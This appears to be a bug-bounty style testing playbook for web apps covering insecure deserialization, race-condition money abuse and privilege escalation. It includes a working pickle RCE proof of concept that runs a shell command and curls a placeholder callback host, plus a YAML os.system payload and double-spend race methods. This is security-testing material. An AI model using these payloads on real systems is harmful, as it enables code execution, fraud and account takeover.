# 🧨 WEBAPP INSECURE-DESERIALIZATION · RACE/TOCTOU · PRIV-ESC DEEP BATTERY
# D-0..D-12 (webapp) — deserialization RCE, race-condition money, privilege escalation
# Deepened beyond SuperElit core — must be unbeatable in these 3 classes

---

# PART 1 — INSECURE DESERIALIZATION (D-0..D-4)

## D-0 — THE CLASS
Untrusted data deserialized into objects → attacker-controlled gadget chain → RCE / file-write / SSRF. Languages: Java, PHP, Python, .NET, Ruby, Node (some).

## D-1 — DETECT (find the sink)
- [ ] Cookie/session storing serialized blob (base64 / hex): `O:8:"stdClass":`, `rO0AB` (Java), `a:5:{` (PHP array), `!!python/object` (YAML).
- [ ] `pickle.loads(...)`, `yaml.load(...)` (unsafe), `JSON.parse` with `__proto__`.
- [ ] `ObjectInputStream.readObject()`, `unserialize()`, `Marshal.load`, `xmlrpc`.
- [ ] API accepting a serialized object in POST body / header / query param.
- [ ] **Signature check?** — if signed (HMAC) → need to bypass signing first (algorithm confusion, key leak).

## D-2 — PHP
- `unserialize($input)` with user input → **PHP object injection / gadget chain** to `__destruct`/`__wakeup` (e.g. phpggc with Symfony/Laravel/RCE gadgets).
- Hunt for a reachable `unserialize()` with attacker-controlled arg.
- If PHP version + extensions vulnerable → possible `phar://` deserialization via file upload (`phar://` + `file_exists` triggers `__destruct`).

## D-3 — JAVA (classic ysoserial)
- `ObjectInputStream.readObject()` on base64 cookie/param.
- **Gadget chains (ysoserial):** CommonsCollections1-7, CommonsBeanutils, Groovy1, URLDNS (detect), etc.
- **No RCE gadget?** — still exploitable for SSRF (URLDNS), file read, DoS.
- **Fastjson** — `@type` gadget → JdbcRowSetImpl SSRF / TemplatesImpl RCE.

## D-4 — PYTHON / NODE / .NET
- **Python pickle:** `pickle.loads` → `__reduce__` → `os.system` / `subprocess`. Craft malicious pickle to RCE.
- **Python yaml:** `yaml.load` (unsafe) → `!!python/object/apply:os.system`.
- **Node:** `node-serialize` `eval()` gadget, `__proto__` pollution → RCE.
- **.NET:** `XmlSerializer` / `BinaryFormatter` / `LosFormatter` (ViewState) → ysoserial.net.

**PoC pattern (pickle RCE):**
```python
import pickle, os
class P():
    def __reduce__(self):
        return (os.system, ("id > /tmp/pwned && curl <CALLBACK>/pwned",))
print(pickle.dumps(P()).hex())  # send as serialized param
```

## D-4b — VERIFY (P6): RCE must show real impact
- Execute command → read output / write file / OOB callback to your listener.
- Screenshot: command output, file, callback hit.

---

# PART 2 — RACE CONDITION / TOCTOU (D-5..D-8)

## D-5 — THE CLASS
Two+ requests race to exploit a non-atomic check-then-act → double-spend, limit bypass, TOCTOU.

## D-6 — MONEY RACES (highest value)
- [ ] **Coupon/reward double-claim** — claim endpoint checks "already claimed?" then credits → parallel claims all pass.
- [ ] **Withdrawal limit** — daily limit checked then deducted → parallel withdrawals exceed limit.
- [ ] **Balance double-spend** — spend balance checked then deducted → race two purchases.
- [ ] **Refund** — refund processed twice.
- [ ] **Signup bonus** — refer + sign up raced.
- [ ] **Voting / points** — vote twice in race.

## D-7 — NON-MONEY RACES (still reportable)
- [ ] **Email verification** — verify email + change email raced → verify then swap.
- [ ] **Profile lock** — set then read raced.
- [ ] **Inventory** — buy last item twice.
- [ ] **File write TOCTOU** — check-then-write to same path (symlink race → arbitrary write).

## D-8 — HOW TO RACE (technique)
- **Turbo Intruder (Burp)** — send N concurrent requests, `single-packet attack` (HTTP/2) for true parallelism.
- **Custom Python:** `concurrent.futures.ThreadPoolExecutor` firing N identical requests simultaneously.
- **The trick:** requests must arrive in the same window (before the first completes and updates state). Use HTTP/2 single-packet or raw socket timing.
- **Verify:** count how many succeeded vs how many should have (1).

**PoC:** fire 20 parallel coupon-claim → count credits received → if >1 → race confirmed.

---

# PART 3 — PRIVILEGE ESCALATION (D-9..D-12)

## D-9 — VERTICAL PRIV-ESC (low → high role)
- [ ] **Role enum** — flip `role=admin`, `isAdmin=true`, `level=3` in request/response (mass assignment).
- [ ] **Admin endpoints** — call `POST /admin/...` with user session (BFLA, see BFLA battery).
- [ ] **Admin-only API** — hidden endpoints (ffuf `admin`, `internal`, `server`).
- [ ] **JWT** — forge admin role in token (weak secret), algorithm confusion.
- [ ] **OAuth** — OAuth response `role` claim manipulated.
- [ ] **Function-level** — user can invoke `changeUserRole`, `approveKyc`, `settleOrder` functions.
- [ ] **Server-side template/param** — `IsAdmin` param honored from user input.

## D-10 — HORIZONTAL PRIV-ESC (user A → user B, see also IDOR)
- [ ] Cross-user resource access (IDOR) to escalate within same role.
- [ ] Impersonation via session/token.

## D-11 — PRIV-ESC × AUTH / SESSION
- [ ] **Session privilege escalation** — session issued with low role, then upgraded via another endpoint.
- [ ] **Token scopes** — OAuth token with low scope, use it on high-scope endpoint.
- [ ] **Cookie tampering** — `userid`, `role`, `plan` fields in cookie honored.

## D-12 — THE TOOL MATRIX
- **ffuf** — admin/role endpoint discovery.
- **Autorize/AuthMatrix** — replay user requests with admin session, check for function-level gaps.
- **jwt_tool** — forge/confuse JWT.
- **Burp** — intercept role field, flip, observe.

---

## D-13 — QUICK CHECKLIST (paste into state/defi_map.md per app)
```
[ ] Any deserialize sink (cookie/blob/unserialize/readObject/pickle/yaml)?
[ ] Deser sink signed? can signing be bypassed?
[ ] PHP unserialize reachable? phar:// vector?
[ ] Java ObjectInputStream / fastjson reachable?
[ ] Python pickle/yaml.load reachable?
[ ] Money race: coupon/reward/withdraw/balance/refund?
[ ] Non-money race: email verify / inventory / file TOCTOU?
[ ] Vertical: role flip? admin endpoint? JWT forge? OAuth role?
[ ] Horizontal: cross-user access (IDOR)?
[ ] Session/token privilege escalation?
[ ] Every privesc/race/deser = PoC with real impact at P6
```
